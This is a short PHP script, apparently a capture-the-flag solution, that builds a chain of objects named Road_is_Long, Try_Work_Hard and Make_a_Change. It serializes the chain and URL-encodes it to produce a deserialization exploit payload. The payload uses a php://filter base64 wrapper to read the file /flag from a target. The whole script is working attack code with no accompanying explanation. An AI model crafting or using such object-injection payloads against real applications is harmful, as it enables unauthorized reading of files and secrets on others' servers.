<?php
class Road_is_Long{
    public $page;
    public $string;
}
class Try_Work_Hard{
    protected $var='php://filter/convert.base64-encode/resource=/flag';

}
class Make_a_Change{
    public $effort;
}
$r = new Road_is_Long();
$t = new Try_Work_Hard();
$m = new Make_a_Change();

$m -> effort = $t;
$r -> string = $m;
$r -> page = $r;

$a = serialize($r);
echo urlencode($a);
?>